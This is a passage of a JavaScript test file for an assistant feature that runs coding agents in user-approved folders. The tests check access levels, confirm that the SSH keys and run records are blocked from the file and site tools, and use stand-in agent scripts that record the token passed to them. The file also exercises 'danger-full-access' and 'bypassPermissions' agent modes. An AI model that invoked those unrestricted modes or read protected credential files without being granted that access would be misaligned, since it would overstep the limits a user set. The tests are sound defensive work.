  const { machines, time, worker, seen, sent, replies, settings, records, judged } = home;
  await worker.receive(6, "Let Codex work in ~/Projects/my-app on this Mac with edit access, and have it fix the failing checkout test in the background.");
  assert.deepEqual(sent, ["coding-agents loaded", "On it. I’ll text you when Codex is done."]);
  await worker.tick();
  await worker.autonomyTick();
  assert.deepEqual(agentTools(seen[3]), backgroundTools, "a background goal with the skill in use is offered four of the eight");
  assert.match(lastResult(seen[4]).error, /tool failed or the arguments were invalid|unavailable/i, "a tool it is not offered cannot be called by name");
  assert.match(lastResult(seen[5]).error, /allowed edit access, and full is more than that/, "and it cannot go above the level Alex gave");
  const started = lastResult(seen[6]);
  assert.equal(started.access, "edit");
  assert.equal(judged.length, 1, "nothing in the background counted as Alex asking");
  assert.deepEqual(await settings(), { agentFolders: [{ computer: "this-mac", folder, access: "edit" }] });
  await worker.autonomyTick();
  assert.equal(sent.at(-1), "Codex is working on the checkout test now.");

  machines.end("local", started.run, { seconds: 300, last: "Fixed. All tests pass." });
  replies.push({ content: "Codex is done in my-app: the checkout test is fixed and all tests pass." });
  time.now += 6 * minute;
  await worker.tick();
  assert.equal(sent.at(-1), "Codex is done in my-app: the checkout test is fixed and all tests pass.");
  assert.deepEqual((await records()).map(item => [item.state, item.told]), [["finished", true]]);
  const autonomySettings = home.autonomy.session({ state: { tasks: [], history: [] }, text: "", supported: new Set() }).tools.find(tool => tool.name === "autonomy_settings");
  assert.equal(autonomySettings.schema.safeParse({ agentFolders: [{ computer: "this-mac", folder, access: "full" }] }).success, false, "the general settings tool cannot change what is allowed");
});

test("the keys, the computer list and the run record in the data folder are closed to the file tools and the site tools", async t => {
  const { base, data, home, use, connect, allow } = await bench(t);
  await connect();
  await allow("this-mac", "edit");
  await use("agent_run_start", { agent: "codex", folder, brief });
  await writeFile(join(data, "computers", "known_hosts"), "macbook.example.ts.net ssh-ed25519 AAAA\n");
  const kept = (await readdir(data, { recursive: true })).filter(name => name !== "computers").sort();
  assert.deepEqual(kept, ["agent-runs.json", "computers/computers.json", "computers/known_hosts", "computers/macbook.key", "computers/macbook.key.pub"], "these are all the files the feature keeps on this Mac");
  const files = Object.fromEntries(createFileTools({ home, protectedFolders: [data] }).map(tool => [tool.name, tool]));
  const closed = (await files.files_read.run({ path: join(data, "anything.txt") })).error;
  assert.match(closed, /credentials|not read/i);
  for (const name of kept) {
    const read = await files.files_read.run({ path: join(data, name) });
    assert.deepEqual(read, { error: closed }, `the file tools read ${name}`);
  }
  assert.ok((await files.files_list.run({ path: join(data, "computers") })).error);
  assert.ok((await files.files_find.run({ query: "macbook", within: data })).error);
  const sites = createSites({ roots: { artifact: join(base, "artifacts"), site: join(base, "sites") }, protectedFolders: [data], env: { HOME: home } });
  const addFolder = sites.tools({ state: {}, run: "conversation", ask: async () => true }).find(tool => tool.name === "site_folder_add");
  for (const path of [data, join(data, "computers")]) assert.match((await addFolder.run({ name: "keys", path })).error, /belongs to the assistant itself/);
});

test("the real script, run by the real shell with stand-in agents, starts a run detached in its folder, keeps its exit status and last message, continues a session, and stops a run by its process group", { skip: process.platform === "win32" }, async t => {
  const base = await realpath(await mkdtemp(join(tmpdir(), "aa-coding-agents-shell-")));
  t.after(() => rm(base, { recursive: true, force: true }));
  const home = join(base, "home");
  const bin = join(home, "bin");
  const work = join(home, "work");
  const data = join(base, "data");
  await mkdir(bin, { recursive: true });
  await mkdir(work);
  const programs = {
    shell: ["#!/bin/sh", `printf '\\nAA_PATH=%s\\n' '${bin}'`],
    claude: ["#!/bin/sh", 'if [ "$1" = "--version" ]; then echo "9.9.9 (Stand-in Code)"; exit 0; fi', "said=$(cat)", 'printf \'%s\' "$*" > "$HOME/work/claude-arguments"',
      'printf \'%s\' "${CLAUDE_CODE_OAUTH_TOKEN:-none}" > "$HOME/work/claude-token"', 'pwd > "$HOME/work/claude-folder"', 'case "$said" in', "*slowly*) sleep 300 & wait ;;", "esac",
      `printf '{"type":"result","is_error":false,"result":"I read: %s","session_id":"${session}"}\\n' "$said"`],
    codex: ["#!/bin/sh", 'if [ "$1" = "--version" ]; then echo "codex-cli 9.9.9"; exit 0; fi', 'printf \'%s\' "$*" > "$HOME/work/codex-arguments"',
      'while [ $# -gt 1 ]; do if [ "$1" = "-o" ]; then kept="$2"; fi; shift; done', "said=$(cat)", `echo '{"type":"thread.started","thread_id":"${session}"}'`,
      'case "$said" in', '*refuse*) echo \'{"type":"turn.failed","error":{"message":"The stand-in refused."}}\'; exit 1 ;;', "esac", 'printf \'Codex stand-in read: %s\' "$said" > "$kept"'],
  };
  for (const [name, lines] of Object.entries(programs)) {
    const file = name === "shell" ? join(home, "shell") : join(bin, name);
    await writeFile(file, lines.join("\n") + "\n");
    await chmod(file, 0o755);
  }
  const credentials = createCredentials({ dataDir: data });
  await credentials.save("CLAUDE_CODE_OAUTH_TOKEN", tokenValue);
  const agents = createCodingAgents({ dataDir: data, home, env: { USER: "sam", SHELL: join(home, "shell") }, credentials, enabled: true });
  const tools = Object.fromEntries(agents.tools({ state: {}, run: "conversation", ask: async () => true }).map(tool => [tool.name, tool]));
  const use = (name, args) => tools[name].run(tools[name].schema.parse(args));
  const ended = async id => {
    for (let tries = 0; tries < 100; tries++) {
      const status = await use("agent_run_status", { run: id });
      if (status.state !== "running") return status;
      await pause(200);
    }
    return assert.fail("the stand-in run did not end");
  };
  const runFolder = id => join(home, ".aa-personal-assistant", "runs", id);
  const noted = async name => readFile(join(work, name), "utf8");

  assert.deepEqual((await use("computer_list", {})).computers[0].agents, { codex: "codex-cli 9.9.9", claude: "9.9.9 (Stand-in Code)" }, "the agents are found through the login shell's own PATH");
  assert.equal((await use("agent_folder_allow", { computer: "this-mac", folder: "~/work", access: "full" })).allowed, true);
  assert.equal((await use("agent_run_start", { agent: "claude", folder: "~/nowhere/../work", brief })).error, "Give the path without . or .. in it.");
  assert.equal((await use("agent_folder_allow", { computer: "this-mac", folder: "~/missing", access: "read" })).allowed, true);
  assert.equal((await use("agent_run_start", { agent: "claude", folder: "~/missing", brief })).error, "There is no folder at that path on that computer.");

  const first = await use("agent_run_start", { agent: "claude", folder: "~/work", brief, access: "edit" });
  const done = await ended(first.run);
  assert.deepEqual([done.state, done.lastMessage], ["finished", `I read: ${brief}`]);
  assert.equal(await noted("claude-arguments"), "-p --output-format json --permission-mode acceptEdits");
  assert.equal(await noted("claude-token"), tokenValue, "the token is in the agent's own environment");
  assert.equal((await noted("claude-folder")).trim(), work, "and the agent is started inside the folder");
  assert.equal(await modeOf(runFolder(first.run)), 0o700);
  assert.deepEqual((await readdir(runFolder(first.run))).sort(), ["agent", "brief", "errors", "exit", "output", "pid", "wrapper"]);
  assert.equal(await readFile(join(runFolder(first.run), "brief"), "utf8"), brief);
  assert.match(await readFile(join(runFolder(first.run), "exit"), "utf8"), /^0 \d+\n$/);
  for (const name of await readdir(join(home, ".aa-personal-assistant"), { recursive: true })) {
    const file = join(home, ".aa-personal-assistant", name);
    if ((await stat(file)).isFile()) assert.ok(!(await readFile(file, "utf8")).includes(tokenValue), `the token was written to ${name}`);
  }

  const second = await use("agent_run_start", { agent: "codex", folder: "~/work", brief });
  assert.deepEqual([(await ended(second.run)).lastMessage, await noted("codex-arguments")],
    [`Codex stand-in read: ${brief}`, `exec -s danger-full-access --skip-git-repo-check --json -o ${join(runFolder(second.run), "last")} -`]);
  const third = await use("agent_run_start", { agent: "codex", folder: "~/work", brief: "Now refuse this one, to show a failure.", continues: second.run });
  assert.deepEqual([(await ended(third.run)).state, (await ended(third.run)).lastMessage], ["failed", "The stand-in refused."]);
  assert.equal(await noted("codex-arguments"), `exec -s danger-full-access --skip-git-repo-check --json -o ${join(runFolder(third.run), "last")} resume ${session} -`);

  const slow = await use("agent_run_start", { agent: "claude", folder: "~/work", brief: "Work slowly on this one so it can be stopped.", continues: first.run });
  let pid = "";
  for (let tries = 0; tries < 100 && !/^\d+$/.test(pid); tries++) {
    pid = (await readFile(join(runFolder(slow.run), "pid"), "utf8").catch(() => "")).trim();
    await pause(100);
  }
  await pause(500);
  assert.equal((await use("agent_run_status", { run: slow.run })).state, "running");
  assert.equal(await noted("claude-arguments"), `-p --output-format json --permission-mode bypassPermissions --resume ${session}`);
  assert.doesNotThrow(() => process.kill(Number(pid), 0), "the run outlived the call that started it");
  assert.equal((await use("agent_run_stop", { run: slow.run })).state, "stopped");
  let alive = true;
  for (let tries = 0; tries < 50 && alive; tries++) {
    try { process.kill(Number(pid), 0); } catch { alive = false; }
    if (alive) await pause(100);
  }
  assert.equal(alive, false, "the wrapper is gone");
  assert.equal((await use("agent_run_status", { run: slow.run })).state, "stopped");
  assert.deepEqual((await use("agent_run_list", {})).runs.map(item => item.state), ["stopped", "failed", "finished", "finished"]);
});
